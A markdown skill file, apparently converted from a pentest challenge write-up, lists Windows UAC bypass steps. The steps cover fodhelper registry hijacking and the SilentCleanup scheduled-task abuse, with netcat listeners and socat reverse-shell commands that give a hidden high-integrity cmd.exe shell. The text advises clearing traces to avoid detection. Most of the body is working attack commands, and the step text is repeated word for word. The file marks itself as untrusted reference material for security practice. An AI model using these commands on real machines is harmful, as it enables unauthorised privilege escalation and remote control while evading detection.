---
id: challenge-uac-bypass-3ea2f5
name: uac bypass
description: Start listener for getting reverse connection in local machine. Add the entry to registry to reverse shell.
category: pwn
triggers: [uac bypass, general, unknown, uac, bypass]
tools: [netcat, socat, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-6c561f9f5a1f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# uac bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-6c561f9f5a1f.json` (`TECH-68E10B9678C8D047`)
**Source validation:** `imported`

## When to use

- uac bypass
- general
- Unknown

## Steps

### 1. Fodhelper (Features on Demand Helper)

Fodhelper manages the Windows features settings. First start listener in local machine for getting incoming connection. In remote Windows machien, add subkey to the registry and execute fodhelper to reverse shell. We should get a shell and elevate High integrity level. To check the IL, run the following command. Finally, we need to clear the above settings to avoid detection.

```bash
nc -lvnp 4444
```

### 2. Fodhelper (Features on Demand Helper) (command 2)

Fodhelper manages the Windows features settings. First start listener in local machine for getting incoming connection. In remote Windows machien, add subkey to the registry and execute fodhelper to reverse shell. We should get a shell and elevate High integrity level. To check the IL, run the following command. Finally, we need to clear the above settings to avoid detection.

```bash
set REG_KEY=HKCU\Software\Classes\ms-settings\Shell\Open\command
set CMD="powershell -windowstyle hidden C:\socat.exe TCP::4444 EXEC:cmd.exe,pipes"
# /v: Value name under the selected key.
# /d: Data to assign to the registry ValueName being added.
# /f: Force overwriting the existing registry entry without prompt.
reg add %REG_KEY% /v "DelegateExecute" /d "" /f
reg add %REG_KEY% /d %CMD% /f & fodhelper.exe
```

### 3. Fodhelper (Features on Demand Helper) (command 3)

Fodhelper manages the Windows features settings. First start listener in local machine for getting incoming connection. In remote Windows machien, add subkey to the registry and execute fodhelper to reverse shell. We should get a shell and elevate High integrity level. To check the IL, run the following command. Finally, we need to clear the above settings to avoid detection.

```bash
whoami /groups | find "Label"
```

### 4. Scheduled Task: Disk Cleanup

Start listener for getting reverse connection in local machine. Add the entry to registry to reverse shell.

```bash
nc -lvnp 4444
```

### 5. Scheduled Task: Disk Cleanup (command 2)

Start listener for getting reverse connection in local machine. Add the entry to registry to reverse shell.

```bash
reg add "HKCU\Environment" /v "windir" /d "cmd.exe /c C:\socat.exe TCP::4444 EXEC:cmd.exe,pipes &REM " /f
# /run: Start the scheduled tasks immediately.
# /tn: Task name
# /I: Idle time
schtasks /run  /tn \Microsoft\Windows\DiskCleanup\SilentCleanup /I
```

## Placeholders to review

`REG_KEY`, `HKCU`, `CMD`, `EXEC`, `REM`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
